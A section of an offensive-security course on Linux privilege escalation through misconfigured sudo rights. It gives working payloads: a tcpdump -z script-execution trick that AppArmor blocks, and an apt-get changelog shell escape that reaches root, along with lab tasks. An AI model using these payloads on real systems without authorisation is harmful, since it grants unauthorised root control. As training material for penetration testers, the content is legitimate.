## 18.4.2 Abusing sudo

URL: https://portal.offsec.com/courses/pen-200-44065/learning/linux-privilege-escalation-45403/insecure-system-components-45457/abusing-sudo-45412

(Portal is one continuous scroll page; 18.4.2 starts after 18.4.1 "Abusing setuid binaries and capabilities" and ends before 18.4.3 "Exploiting kernel vulnerabilities".)

On UNIX systems, the sudo utility can be used to execute a command with elevated privileges. To be able to use sudo, our low-privileged user account must be a member of the sudo group (on Debian based Linux distributions). The word "sudo" stands for "Superuser-Do", and we can think of it as changing the effective user-id of the executed command.

Custom configurations of sudo-related permissions can be applied in the /etc/sudoers file. We can use the -l or --list option to list the allowed commands for the current user.

```
joe@debian-privesc:~$ sudo -l
[sudo] password for joe:
Matching Defaults entries for joe on debian-privesc:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User joe may run the following commands on debian-privesc:
    (ALL) (ALL) /usr/bin/crontab -l, /usr/sbin/tcpdump, /usr/bin/apt-get
```
Listing 48 - Inspecting current user's sudo permissions

From the output in listing 48, we notice that only crontab jobs, tcpdump, and apt-get utilities are listed as allowing sudo commands.

If the /etc/sudoers configurations are too permissive, a user could abuse the short-lived administrative right to obtain permanent root access.

Since the first of the three permitted commands does not allow us to edit any crontab, it's unlikely that we could use this to find any escalation route. The second command looks more promising, so let's browse GTFObins for suggestions on how to abuse it.

Running the hinted commands, however, reveals an unexpected outcome:

```
joe@debian-privesc:~$ COMMAND='id'
joe@debian-privesc:~$ TF=$(mktemp)
joe@debian-privesc:~$ echo "$COMMAND" > $TF
joe@debian-privesc:~$ chmod +x $TF
joe@debian-privesc:~$ sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z $TF -Z root
[sudo] password for joe:
dropped privs to root
tcpdump: listening on lo, link-type EN10MB (Ethernet), capture size 262144 bytes
...
compress_savefile: execlp(/tmp/tmp.c5hrJ5UrsF, /dev/null) failed: Permission denied
```
Listing 49 - Attempting to abuse tcpdump sudo permissions

Surprisingly, once we've executed the suggested command-set, we are prompted with a "permission denied" error message.

To further investigate the culprit, we can inspect the syslog file for any occurrence of the tcpdump keyword.

```
joe@debian-privesc:~$ cat /var/log/syslog | grep tcpdump
...
Aug 29 02:52:14 debian-privesc kernel: [ 5742.171462] audit: type=1400 audit(1661759534.607:27): apparmor="DENIED" operation="exec" profile="/usr/sbin/tcpdump" name="/tmp/tmp.c5hrJ5UrsF" pid=12280 comm="tcpdump" requested_mask="x" denied_mask="x" fsuid=0 ouid=1000
```
Listing 50 - Inspecting the syslog file for 'tcpdump' related events

The output in Listing 50 shows that the audit daemon has logged our privilege escalation attempt. Closer inspection reveals that AppArmor was triggered and blocked us.

AppArmor is a kernel module that provides mandatory access control (MAC) on Linux systems by running various application-specific profiles, and it's enabled by default on Debian 10. We can verify AppArmor's status as the root user using the aa-status command.

```
joe@debian-privesc:~$ su - root
Password:
root@debian-privesc:~# aa-status
apparmor module is loaded.
20 profiles are loaded.
18 profiles are in enforce mode.
   /usr/bin/evince
   /usr/bin/evince-previewer
   /usr/bin/evince-previewer//sanitized_helper
   /usr/bin/evince-thumbnailer
   /usr/bin/evince//sanitized_helper
   /usr/bin/man
   /usr/lib/cups/backend/cups-pdf
   /usr/sbin/cups-browsed
   /usr/sbin/cupsd
   /usr/sbin/cupsd//third_party
   /usr/sbin/tcpdump
...
2 profiles are in complain mode.
   libreoffice-oopslash
   libreoffice-soffice
3 processes have profiles defined.
3 processes are in enforce mode.
   /usr/sbin/cups-browsed (502)
   /usr/sbin/cupsd (654)
   /usr/lib/cups/notifier/dbus (658) /usr/sbin/cupsd
0 processes are in complain mode.
0 processes are unconfined but have a profile defined.
```
Listing 51 - Verifying AppArmor status

Listing 51 confirms that tcpdump is actively protected with a dedicated AppArmor profile.

Since the first two commands from the sudoers file did not work, let's examine the third allowed sudo command: apt-get. Returning to GTFOBins, we'll select the first option (a). The payload first runs the changelog apt-get command option, invoking the less application from which we can execute a bash shell.

```
sudo apt-get changelog apt
!/bin/sh
```
Listing 52 - 'Apt-get' privilege escalation payload

We can try the above commands as the joe user by copying them in our active shell.

```
joe@debian-privesc:~$ sudo apt-get changelog apt
...
Fetched 459 kB in 0s (39.7 MB/s)
# id
uid=0(root) gid=0(root) groups=0(root)
```
Listing 53 - Obtaining a root shell by abusing sudo permissions

Excellent! We managed to obtain a privileged root shell by abusing a misconfigured sudo configuration.

In the final section, we'll learn how to enumerate Linux kernel exploits and investigate how to elevate privileges through them.

### Resources

Some of the labs require you to start the target machine(s) below.

Please note that the IP addresses assigned to your target machines may not match those referenced in the Module text and video.

- Linux Privilege Escalation - Abusing Sudo - VM #1
- Linux Privilege Escalation - Abusing Sudo - VM #2

### Labs

Task · Linux Privilege Escalation - Abusing Sudo - VM #1
1. Connect to VM 1 and repeat the steps discussed in this section in order to obtain a root shell. Which kernel modules enforce MAC policies to further protect the system?

Task · Linux Privilege Escalation - Abusing Sudo - VM #2
2. Connect to VM 2 and gain a root shell by abusing a sudo misconfiguration.
